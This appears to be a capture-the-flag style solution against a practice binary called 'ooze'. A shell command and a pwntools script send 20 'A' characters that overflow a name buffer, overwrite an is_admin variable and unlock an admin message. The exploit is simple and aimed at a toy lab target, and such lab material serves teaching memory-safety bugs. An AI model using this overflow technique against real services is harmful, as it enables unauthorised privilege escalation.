$ python3 -c "print('A' * 20)" | ./ooze
Welcome to the Slime Lab! Write your name on the badge:
Hello, AAAAAAAAAAAAAAAAAAAA!
is_admin = 1094795585
Admin badge detected. The ooze lets you through...


from pwn import *
p = process("./ooze")          # or remote("host", port) for a server
p.sendline(b"A" * 20)
print(p.recvall().decode())